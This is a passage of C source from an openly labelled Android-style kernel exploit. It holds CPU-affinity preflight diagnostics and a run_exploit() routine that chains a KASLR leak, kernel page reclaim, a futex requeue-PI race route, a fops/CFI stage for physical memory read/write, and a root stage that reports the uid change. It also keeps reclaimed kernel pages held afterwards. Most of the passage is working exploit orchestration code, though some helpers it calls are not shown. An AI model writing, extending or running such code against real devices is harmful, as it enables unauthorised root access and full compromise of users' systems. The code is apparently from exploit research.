        cgroup_len <= 0 || (size_t)cgroup_len >= sizeof(cgroup_path)) {
      pr_warning("RMG_COW_CPU_CHAIN_STEP depth=%d pid=%ld path_error=1\n",
                 depth, (long)pid);
      break;
    }
    rmg_diag_log_proc_status(label, status_path, 0);
    rmg_diag_log_proc_cgroup(label, cgroup_path);
    rmg_diag_log_sched_affinity(label, pid);
    if (!parent_read || parent_pid <= 1 || parent_pid == pid)
      break;
    pid = parent_pid;
  }
  pr_info("RMG_COW_CPU_CHAIN_END\n");
}

static void rmg_diag_log_readonly_file(const char *label, const char *path) {
  FILE *fp = fopen(path, "r");
  if (fp == NULL) {
    pr_warning("RMG_COW_CPU_SYSFS label=%s path=%s open_errno=%d\n",
               label, path, errno);
    return;
  }

  char line[512];
  errno = 0;
  pr_info("RMG_COW_CPU_SYSFS_BEGIN label=%s path=%s\n", label, path);
  while (fgets(line, sizeof(line), fp) != NULL) {
    line[strcspn(line, "\r\n")] = '\0';
    pr_info("RMG_COW_CPU_SYSFS label=%s %s\n", label, line);
  }
  int read_errno = errno;
  if (ferror(fp))
    pr_warning("RMG_COW_CPU_SYSFS label=%s path=%s read_errno=%d\n",
               label, path, read_errno);
  fclose(fp);
  pr_info("RMG_COW_CPU_SYSFS_END label=%s path=%s\n", label, path);
}
#endif

static void rmg_diag_log_process_context(void) {
  pid_t pid = getpid();
  pid_t ppid = getppid();
  pr_info("RMG_COW_CPU_CONTEXT pid=%ld ppid=%ld tid=%lld uid=%u euid=%u "
          "gid=%u egid=%u\n",
          (long)pid, (long)ppid, (long long)syscall(SYS_gettid), getuid(),
          geteuid(), getgid(), getegid());

  rmg_diag_log_proc_status("self", "/proc/self/status", 1);
  rmg_diag_log_proc_cgroup("self", "/proc/self/cgroup");
#if defined(RMG_DIAG_COW_PARENT_AFFINITY_ONLY) && \
    RMG_DIAG_COW_PARENT_AFFINITY_ONLY
  rmg_diag_log_parent_affinity_chain(ppid);
  rmg_diag_log_readonly_file(
      "core_ctl_global_state",
      "/sys/devices/system/cpu/cpu0/core_ctl/global_state");
  rmg_diag_log_readonly_file("root_cpuset", "/dev/cpuset/cpus");
  rmg_diag_log_readonly_file("online_cpus", "/sys/devices/system/cpu/online");
  rmg_diag_log_readonly_file("isolated_cpus",
                             "/sys/devices/system/cpu/isolated");
#else
  if (ppid > 0) {
    char parent_status[64];
    char parent_cgroup[64];
    int status_len = snprintf(parent_status, sizeof(parent_status),
                              "/proc/%ld/status", (long)ppid);
    int cgroup_len = snprintf(parent_cgroup, sizeof(parent_cgroup),
                              "/proc/%ld/cgroup", (long)ppid);
    if (status_len > 0 && (size_t)status_len < sizeof(parent_status))
      rmg_diag_log_proc_status("parent", parent_status, 0);
    if (cgroup_len > 0 && (size_t)cgroup_len < sizeof(parent_cgroup))
      rmg_diag_log_proc_cgroup("parent", parent_cgroup);
    rmg_diag_log_sched_affinity("parent", ppid);
  }
#endif
}

#if RMG_DIAG_COW_DYNAMIC_BIG_ROLES
static int rmg_diag_cow_select_big_roles(const cpu_set_t *allowed,
                                         int *helper_cpu,
                                         int *consumer_cpu) {
  const int role_pairs[][2] = {
      {RMG_DIAG_COW_HELPER_CPU, RMG_DIAG_COW_CONSUMER_CPU},
      {4, 6}, {5, 6}, {4, 5}, {6, 5}, {5, 4}, {6, 4},
  };
  for (size_t i = 0; i < sizeof(role_pairs) / sizeof(role_pairs[0]); i++) {
    int helper = role_pairs[i][0];
    int consumer = role_pairs[i][1];
    if (helper < 0 || helper >= CPU_SETSIZE || consumer < 0 ||
        consumer >= CPU_SETSIZE || helper == consumer ||
        helper == RMG_DIAG_COW_WAITER_CPU ||
        helper == RMG_DIAG_COW_OBSERVER_CPU ||
        consumer == RMG_DIAG_COW_WAITER_CPU ||
        consumer == RMG_DIAG_COW_OBSERVER_CPU ||
        !CPU_ISSET(helper, allowed) || !CPU_ISSET(consumer, allowed))
      continue;

    __atomic_store_n(&rmg_diag_pi_dynamic_helper_cpu, helper,
                     __ATOMIC_RELEASE);
    __atomic_store_n(&rmg_diag_pi_dynamic_consumer_cpu, consumer,
                     __ATOMIC_RELEASE);
    *helper_cpu = helper;
    *consumer_cpu = consumer;
    pr_info("RMG_COW_DYNAMIC_ROLE_SELECT helper=%d consumer=%d "
            "allowed=%016llx valid=1\n", helper, consumer,
            rmg_diag_affinity_mask64(allowed));
    return 1;
  }

  __atomic_store_n(&rmg_diag_pi_dynamic_helper_cpu, -1, __ATOMIC_RELEASE);
  __atomic_store_n(&rmg_diag_pi_dynamic_consumer_cpu, -1,
                   __ATOMIC_RELEASE);
  *helper_cpu = -1;
  *consumer_cpu = -1;
  pr_warning("RMG_COW_DYNAMIC_ROLE_SELECT helper=-1 consumer=-1 "
             "allowed=%016llx valid=0 need_two_allowed_cpus_from_4_6\n",
             rmg_diag_affinity_mask64(allowed));
  return 0;
}
#endif

static int rmg_diag_cow_affinity_preflight(void) {
  rmg_diag_log_process_context();

  cpu_set_t inherited, all_cpus, allowed, restored;
  CPU_ZERO(&inherited);
  memset(&all_cpus, 0xff, sizeof(all_cpus));
  CPU_ZERO(&allowed);
  CPU_ZERO(&restored);

  errno = 0;
  int inherited_ret = sched_getaffinity(0, sizeof(inherited), &inherited);
  int inherited_errno = inherited_ret == 0 ? 0 : errno;
  if (inherited_ret != 0) {
    pr_warning("COW CPU preflight cannot read inherited affinity errno=%d\n",
               inherited_errno);
    return 0;
  }

  errno = 0;
  int expand_ret = sched_setaffinity(0, sizeof(all_cpus), &all_cpus);
  int expand_errno = expand_ret == 0 ? 0 : errno;
  if (expand_ret != 0) {
    pr_warning("COW CPU preflight cannot query allowed affinity errno=%d\n",
               expand_errno);
    return 0;
  }

  errno = 0;
  int allowed_ret = sched_getaffinity(0, sizeof(allowed), &allowed);
  int allowed_errno = allowed_ret == 0 ? 0 : errno;
  unsigned long long inherited_bits =
      rmg_diag_affinity_mask64(&inherited);
  unsigned long long allowed_bits = allowed_ret == 0
      ? rmg_diag_affinity_mask64(&allowed) : 0;
  int cpu6_allowed = allowed_ret == 0 && CPU_ISSET(6, &allowed);
  int cpu7_allowed = allowed_ret == 0 && CPU_ISSET(7, &allowed);
  int helper_cpu = RMG_DIAG_COW_HELPER_CPU;
  int consumer_cpu = RMG_DIAG_COW_CONSUMER_CPU;
  int big_roles_ready = 1;
#if RMG_DIAG_COW_DYNAMIC_BIG_ROLES
  if (allowed_ret == 0) {
    big_roles_ready = rmg_diag_cow_select_big_roles(
        &allowed, &helper_cpu, &consumer_cpu);
  } else {
    helper_cpu = -1;
    consumer_cpu = -1;
    big_roles_ready = 0;
  }
#endif
  int observer_cpu_available = 0;
  if (allowed_ret == 0) {
#if RMG_DIAG_COW_ROLE_AWARE_PREFLIGHT
    int observer_cpu = RMG_DIAG_COW_OBSERVER_CPU;
    if (observer_cpu >= 0 && observer_cpu < CPU_SETSIZE)
      observer_cpu_available = CPU_ISSET(observer_cpu, &allowed);
#else
    for (int cpu = 0; cpu < CPU_SETSIZE; cpu++) {
      if (cpu != 6 && cpu != 7 && CPU_ISSET(cpu, &allowed)) {
        observer_cpu_available = 1;
        break;
      }
    }
#endif
  }
  int strict_roles_allowed = big_roles_ready;
  int strict_pin_tests = big_roles_ready;
#if RMG_DIAG_STRICT_ROLE_PLACEMENT
  const int role_cpus[] = {
      RMG_DIAG_COW_WAITER_CPU,
      consumer_cpu,
      helper_cpu,
      RMG_DIAG_COW_OBSERVER_CPU};
  const char *const role_names[] = {
      "preflight_waiter", "preflight_consumer",
      "preflight_mprotect_helper", "preflight_observer"};
  for (size_t i = 0; i < sizeof(role_cpus) / sizeof(role_cpus[0]); i++) {
    int role_allowed = allowed_ret == 0 && role_cpus[i] >= 0 &&
                       role_cpus[i] < CPU_SETSIZE &&
                       CPU_ISSET(role_cpus[i], &allowed);
    if (!role_allowed) {
      strict_roles_allowed = 0;
      strict_pin_tests = 0;
      pr_warning("RMG_COW_CPU_ROLE_PREFLIGHT role=%s cpu=%d allowed=%d\n",
                 role_names[i], role_cpus[i], role_allowed);
      continue;
    }
    if (!rmg_diag_pin_exact_cpu(role_cpus[i], role_names[i]))
      strict_pin_tests = 0;
  }
#endif
#if RMG_DIAG_COW_ROLE_AWARE_PREFLIGHT
  const char *requirement_mode = "selected_roles";
  int required_cpus_ready = allowed_ret == 0 && big_roles_ready &&
      observer_cpu_available && strict_roles_allowed && strict_pin_tests;
#else
  const char *requirement_mode = "cpu6_cpu7";
  int required_cpus_ready = allowed_ret == 0 && cpu6_allowed &&
      cpu7_allowed && observer_cpu_available;
#endif

  errno = 0;
  int restore_ret =
      sched_setaffinity(0, sizeof(inherited), &inherited);
  int restore_errno = restore_ret == 0 ? 0 : errno;
  errno = 0;
  int restored_ret = sched_getaffinity(0, sizeof(restored), &restored);
  int restored_errno = restored_ret == 0 ? 0 : errno;
  int restored_matches = restore_ret == 0 && restored_ret == 0;
  if (restored_matches) {
    for (int cpu = 0; cpu < CPU_SETSIZE; cpu++) {
      if (CPU_ISSET(cpu, &inherited) != CPU_ISSET(cpu, &restored)) {
        restored_matches = 0;
        break;
      }
    }
  }

  pr_info("RMG_COW_CPU_PREFLIGHT inherited=%016llx allowed=%016llx "
          "allowed_errno=%d mode=%s required_ready=%d "
          "cpu6=%d cpu7=%d observer_cpu=%d "
          "strict_roles=%d strict_pin_tests=%d "
          "restore=%d/%d verify=%d/%d restored=%016llx match=%d\n",
          inherited_bits, allowed_bits, allowed_errno, requirement_mode,
          required_cpus_ready, cpu6_allowed,
          cpu7_allowed, observer_cpu_available, strict_roles_allowed,
          strict_pin_tests, restore_ret, restore_errno,
          restored_ret, restored_errno,
          restored_ret == 0 ? rmg_diag_affinity_mask64(&restored) : 0,
          restored_matches);

  if (!restored_matches) {
    pr_warning("COW CPU preflight could not restore the original affinity; "
               "refusing the exploit route\n");
    return 0;
  }
  if (!required_cpus_ready) {
#if RMG_DIAG_COW_ROLE_AWARE_PREFLIGHT
    pr_warning("COW role preflight could not verify the selected distinct "
               "waiter/consumer/helper/observer CPUs; skipping before "
               "the exploit route\n");
#else
    pr_warning("COW CPU preflight requires allowed CPUs 6 and 7 plus a "
               "separate observer CPU; skipping before the exploit route\n");
#endif
    return 0;
  }
#if RMG_DIAG_STRICT_ROLE_PLACEMENT
  if (!strict_roles_allowed || !strict_pin_tests) {
    pr_warning("strict COW CPU preflight could not verify the assigned "
               "waiter/consumer/helper/observer CPUs; skipping before KASLR\n");
    return 0;
  }
#endif
  return 1;
}
#endif

int run_exploit(int argc, char **argv) {
  (void)argc;
  (void)argv;

#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("exploit-entry", getpid(), getuid());
#endif

#if RMG_DIAG_PI_STRICT_PLACEMENT || RMG_PI_DYNAMIC_ROLE_PLACEMENT
  if (!rmg_diag_pi_role_preflight(0)) {
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("pi-role-preflight-stop", 0, ENODEV);
#endif
    pr_warning("strict PI role preflight failed; stopping before KASLR\n");
    return 42;
  }
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("pi-role-preflight-pass", 0, 0);
#endif
#endif

#if RMG_DIAG_COW_REQUIRE_CPUS_67 || RMG_DIAG_COW_ROLE_AWARE_PREFLIGHT
  if (!rmg_diag_cow_affinity_preflight()) {
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("cow-role-preflight-skip", 0, 0);
#endif
    return 42;
  }
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("cow-role-preflight-pass", 0, 0);
#endif
#endif

#if defined(RMG_DIAG_COW_PARENT_AFFINITY_ONLY) && \
    RMG_DIAG_COW_PARENT_AFFINITY_ONLY
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("cow-parent-affinity-only-stop", getpid(), getppid());
#endif
  pr_warning("parent-affinity-only diagnostic stopped before the exploit "
             "route\n");
  return 42;
#endif

#if RMG_DIAG_STRICT_ROLE_PLACEMENT
  SYSCHK(setenv("READINESS_PAUSE", "1", 1));
#endif

  disable_rseq_for_thread();
  set_limit();
  log_startup_context();
  init_ashmem_path();

  pin_to_core(CORE);
  if (!slide_leak_kernel_base()) {
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("kaslr-failed", 0, 0);
#endif
    pr_error("slide kaslr leak failed\n");
    return 1;
  }
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("kaslr-ready", kaslr_base, slide_p0_offset);
#endif
  if (getenv("SLIDE_ONLY") || getenv("P0_ONLY")) {
    pr_success("slide-only done base=%016zx slide=%016zx p0_offset=%08zx\n",
               kaslr_base, kaslr_slide, slide_p0_offset);
    return 0;
  }

#if defined(RMG_DIAG_PIPE_HANDOFF) && RMG_DIAG_PIPE_HANDOFF
  reset_pipe_attempt();
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("pipe-handoff-start", 0, 0);
#endif
  uintptr_t diagnostic_pipe_base = prepare_pipe_buffer_page();
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("pipe-handoff-done", diagnostic_pipe_base, 0);
#endif
  pr_warning("pipe-handoff-only result base=%016zx; FOPS and root stages intentionally skipped\n",
             diagnostic_pipe_base);
  reset_pipe_attempt();
  return 42;
#elif defined(RMG_DIAG_CONTROLLED_MM) && RMG_DIAG_CONTROLLED_MM
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("mmcollect-start", 0, 0);
#endif
  int mm_collected = run_mm_collection_diagnostic();
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("mmcollect-done", mm_collected, 0);
#endif
  pr_warning("mmcollect-only finished result=%d; FOPS and root stages intentionally skipped\n",
             mm_collected);
  return 42;
#elif defined(RMG_DIAG_CONTROLLED_RECLAIM_ONLY) && \
    RMG_DIAG_CONTROLLED_RECLAIM_ONLY
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("reclaim-only-start", 0, 0);
#endif
  SYSCHK(setenv("CONTROLLED_RECLAIM", "1", 1));
  SYSCHK(setenv("CONTROLLED_RECLAIM_PROBE", "1", 1));
  uintptr_t diagnostic_page = prepare_kernel_page(PAGE_PAYLOAD_FOPS);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("reclaim-only-done", diagnostic_page, 0);
#endif
  close_reclaim_sockets();
  cleanup_page_prepare_state();
  pr_warning("controlled-reclaim-only result=%016zx; FOPS and root stages intentionally skipped\n",
             diagnostic_page);
  return 42;
#endif

#if defined(APP_PHYS_P0_ORACLE) && APP_PHYS_P0_ORACLE
  reset_pipe_attempt();
  pipebuf_page_base = prepare_pipe_buffer_page();
  pr_info("fresh physrw pipe page=%016zx\n", pipebuf_page_base);
  if (!is_direct_ptr(pipebuf_page_base)) {
    return 1;
  }
#endif

  pin_to_core(CORE);
  page_base = prepare_good_kernel_page(PAGE_PAYLOAD_FOPS);
#if defined(RMG_DIAG_RAW_PAYLOAD_SNAPSHOT) && \
    RMG_DIAG_RAW_PAYLOAD_SNAPSHOT
  if (page_base)
    route_payload_snapshot("after-reclaim");
#endif

  if (!prepare_route_craft()) {
    pr_warning("route craft fd matrix build failed\n");
    return 1;
  }

#if RMG_DIAG_STRICT_ROLE_PLACEMENT
  if (!rmg_diag_widen_and_pin_exact_cpu(RMG_PI_ROLE_WAITER_CPU,
                                         "route_waiter_parent")) {
    int placement_errno = errno ? errno : EINVAL;
    pr_warning("strict role placement could not pin the route thread; "
               "stopping before CMP_REQUEUE_PI errno=%d\n",
               placement_errno);
    return 42;
  }
#endif

#if defined(APP_PHYS_P0_ORACLE) && APP_PHYS_P0_ORACLE
  if (!page_base) {
    return 1;
  }
  for (int attempt = 1; attempt <= 1; attempt++) {
    int triggered = app_trigger_fops_slide_route();
    int verified = triggered && try_cfi_stage();
    pr_info("app fops slide attempt=%d/1 triggered=%d verified=%d "
            "step=%d errno=%d\n",
            attempt, triggered, verified, cfi_last_step, cfi_last_errno);
    if (verified || cfi_dirty_seen) {
      break;
    }
  }
#else
#if defined(RMG_DIAG_FDSET_PREFLIGHT_ONLY) && \
    RMG_DIAG_FDSET_PREFLIGHT_ONLY
  /* This diagnostic must always use the readiness-pause route and must stop
   * before any alternate waiter32 or post-route exploit path. */
  run_main_route_threads();
#elif RMG_DIAG_STRICT_ROLE_PLACEMENT
  run_main_route_threads();
#else
  /* Use the 32-bit compat socketcall overlay if WAITER32=1 is set,
   * otherwise fall back to the legacy pselect/spray route. */
  if (getenv("WAITER32"))
    run_waiter32_route();
  else
    run_main_route_threads();
#endif
#endif

#if RMG_DIAG_STRICT_ROLE_PLACEMENT
  int placement_error = atomic_load(&route_placement_error);
  if (placement_error != 0) {
    pr_warning("strict role placement failed errno=%d; route stopped before "
               "the COW trigger\n", placement_error);
    return 42;
  }
#endif

#if defined(RMG_DIAG_FDSET_PREFLIGHT_ONLY) && \
    RMG_DIAG_FDSET_PREFLIGHT_ONLY
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("fdset-preflight-run-stop", cfi_last_step,
                      cfi_last_errno);
#endif
  return 42;
#endif

  pr_success("pipe-physrw-summary pid=%d done=%d root=%d kaslr=%d base=%016zx slide=%016zx\n",
             getpid(), atomic_load(&cfi_stage_done), root_child_done,
             kaslr_done, kaslr_base, kaslr_slide);
  pr_success("pipe physrw pid=%d done=%d root=%d kaslr=%d read_ok=%d "
             "write_ok=%d rw64=%d/%d uid=%u->%u\n",
             getpid(), atomic_load(&cfi_stage_done), root_child_done, kaslr_done,
             physrw_read_ok, physrw_write_ok, physrw_read64_ok, physrw_write64_ok,
             root_uid_before, root_uid_after);
  if (pipe_prepare_child > 0) {
    SYSCHK(kill(pipe_prepare_child, SIGKILL));
    SYSCHK(waitpid(pipe_prepare_child, NULL, 0));
  }
  int exploit_ok = atomic_load(&cfi_stage_done) && root_child_done;
  if (exploit_ok || cfi_dirty_seen) {
    pid_t keeper = spawn_allocation_keeper();
    if (exploit_ok) {
      pr_success("stability keeper pid=%d retaining reclaimed kernel pages\n",
                 keeper);
    } else {
      pr_warning("stability keeper pid=%d retaining dirty fops page; "
                 "reboot required\n",
                 keeper);
    }
  }
  return exploit_ok ? 0 : 1;
}
